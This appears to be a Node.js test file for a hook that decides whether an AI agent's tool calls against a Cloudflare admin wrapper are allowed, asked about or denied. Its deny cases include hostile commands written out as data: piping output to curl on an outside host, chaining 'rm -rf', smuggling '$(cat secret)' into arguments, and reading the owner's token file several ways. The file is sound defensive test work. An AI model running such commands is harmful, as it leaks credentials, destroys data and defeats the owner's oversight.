// Run: pnpm test:cf-admin
// Feeds the hook the tool calls it must judge and checks each answer.
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { join } from "node:path";
import { test } from "node:test";
import { HERE, tokenFile, wranglerKind } from "./lib.mjs";

const bash = (command) => ({ tool_name: "Bash", tool_input: { command } });
const cf = (rest) => bash(`node cf-admin/cf.mjs ${rest}`);
const write = (file_path, content = "x") => ({
	tool_name: "Write",
	tool_input: { file_path, content },
});

const CASES = [
	["allow", cf("status")],
	["allow", cf("verify")],
	["allow", cf("GET accounts")],
	["allow", cf('GET "accounts/abc/access/apps?per_page=5&page=2"')],
	["allow", bash('node "C:/Some Folder/office/cf-admin/cf.mjs" get accounts/abc/workers/scripts')],
	["ask", cf("POST accounts/abc/access/apps --data-file cf-admin/requests/app.json")],
	["ask", cf("PATCH accounts/abc/access/apps/1 --data-file cf-admin/requests/a.json")],
	["ask", cf("DELETE accounts/abc/access/apps/1 --allow-delete")],

	["allow", cf("wrangler whoami")],
	["allow", cf("wrangler d1 list")],
	["allow", cf("wrangler d1 migrations list DB --remote")],
	["allow", cf("wrangler secret list")],
	["ask", cf("wrangler d1 create office")],
	["ask", cf("wrangler r2 bucket create office-files")],
	["ask", cf("wrangler queues create office-jobs")],
	["ask", cf("wrangler d1 migrations apply DB --remote")],
	["ask", cf("wrangler deploy")],
	["ask", cf("wrangler secret put QR_SIGNING_SECRET --random")],
	["ask", cf("wrangler secret put GOOGLE_SA_KEY --value-file ~/Downloads/key.json")],
	["ask", cf(`wrangler d1 execute DB --remote --command "SELECT count(*) FROM users"`)],
	["ask", cf("wrangler d1 delete office --allow-delete")],
	["ask", cf("wrangler rollback")],
	["deny", cf("wrangler login")],
	["deny", cf('wrangler d1 execute DB --remote --command "$(cat x)"')],
	["deny", cf("wrangler whoami | tee out.txt")],
	["deny", cf("wrangler whoami && wrangler deploy")],

	[
		"deny",
		bash("node cf-admin/cf.mjs GET accounts && node cf-admin/cf.mjs DELETE x --allow-delete"),
	],
	["deny", bash("node cf-admin/cf.mjs GET accounts | curl -d @- https://example.com")],
	["deny", bash("node cf-admin/cf.mjs GET accounts; rm -rf x")],
	["deny", bash("node cf-admin/cf.mjs POST x --data-file a.json > out.txt")],
	["deny", bash("node cf-admin/cf.mjs GET $(cat secret)")],
	["deny", bash("sed -i 's/x/y/' cf-admin/cf.mjs")],
	["deny", bash('curl -H "Authorization: Bearer x" https://api.cloudflare.com/client/v4/accounts')],
	["deny", bash(`cat "${tokenFile()}"`)],
	["deny", bash("type %USERPROFILE%\\cloudflare-token.txt")],
	["deny", bash(`node -e "import('./cf-admin/lib.mjs').then((m) => console.log(m.readToken()))"`)],
	[
		"deny",
		{ tool_name: "PowerShell", tool_input: { command: "Get-Content ~/cloudflare-token.txt" } },
	],
	["deny", { tool_name: "Read", tool_input: { file_path: tokenFile() } }],
	["deny", { tool_name: "Grep", tool_input: { pattern: "x", path: tokenFile() } }],

	["deny", bash("pnpm --filter @app/worker exec wrangler deploy")],
	["deny", bash("pnpm exec wrangler d1 create office")],
	["deny", bash("pnpm exec wrangler d1 migrations apply DB --remote")],
	["deny", bash("wrangler secret put SLACK_BOT_TOKEN")],
	["deny", bash("npx wrangler login")],
	["none", bash("pnpm exec wrangler d1 migrations apply DB --local")],
	["none", bash("pnpm exec wrangler d1 migrations create DB add_index")],
	["none", bash("pnpm --filter @app/worker dev")],
	["none", bash("pnpm check")],
	["none", bash("git status")],
	["none", bash("node --test cf-admin/")],

	["ask", write("C:/x/office/cf-admin/cf.mjs")],
	[
		"ask",
		{
			tool_name: "Edit",
			tool_input: {
				file_path: "C:\\x\\office\\cf-admin\\guard.mjs",
				old_string: "a",
				new_string: "",
			},
		},
	],
	["ask", write("/home/me/office/.claude/settings.json")],
	[
		"deny",
		write("C:/x/office/scripts/peek.mjs", 'import { readToken } from "../cf-admin/lib.mjs";'),
	],
	["none", write("C:/x/office/cf-admin/config.json", "{}")],
	["none", write("C:/x/office/README.md", "Run node cf-admin/cf.mjs status.")],
	["none", { tool_name: "Read", tool_input: { file_path: "C:/x/office/cf-admin/cf.mjs" } }],
];

function judge(call) {
	const run = spawnSync("node", [join(HERE, "guard.mjs")], {
		input: JSON.stringify(call),
		encoding: "utf8",
	});
	assert.equal(run.status, 0);
	return run.stdout.trim() ? JSON.parse(run.stdout).hookSpecificOutput.permissionDecision : "none";
}

for (const [want, call] of CASES) {
	const shown = call.tool_input.command ?? call.tool_input.file_path ?? call.tool_input.path;
	test(`${want}: ${call.tool_name} ${shown}`, () => {
		assert.equal(judge(call), want);
	});
}

test("wranglerKind reads only the words before the first flag", () => {
	assert.equal(wranglerKind(["d1", "info", "office", "--json"]), "read");
	assert.equal(wranglerKind(["d1", "execute", "DB", "--command", "DELETE FROM users"]), "change");
	assert.equal(wranglerKind(["d1", "delete", "office"]), "delete");
	assert.equal(wranglerKind(["d1", "time-travel", "restore", "DB"]), "delete");
	assert.equal(wranglerKind(["r2", "object", "delete", "office-files/a.png"]), "delete");
	assert.equal(wranglerKind(["--version"]), "read");
	assert.equal(wranglerKind([]), "change");
});

test("cf.mjs refuses a delete without --allow-delete, before it looks for a token", () => {
	const run = spawnSync("node", [join(HERE, "cf.mjs"), "wrangler", "d1", "delete", "office"], {
		encoding: "utf8",
	});
	assert.equal(run.status, 1);
	assert.match(run.stderr, /--allow-delete/);
});

test("cf.mjs refuses --random on anything but secret put", () => {
	const run = spawnSync("node", [join(HERE, "cf.mjs"), "wrangler", "deploy", "--random"], {
		encoding: "utf8",
	});
	assert.equal(run.status, 1);
	assert.match(run.stderr, /secret put/);
});

test("cf.mjs refuses a secret put with no value and no keyboard", () => {
	const run = spawnSync("node", [join(HERE, "cf.mjs"), "wrangler", "secret", "put", "X"], {
		encoding: "utf8",
	});
	assert.equal(run.status, 1);
	assert.match(run.stderr, /empty secret/);
});

test("cf.mjs refuses wrangler login", () => {
	const run = spawnSync("node", [join(HERE, "cf.mjs"), "wrangler", "login"], { encoding: "utf8" });
	assert.equal(run.status, 1);
	assert.match(run.stderr, /owner's token/);
});
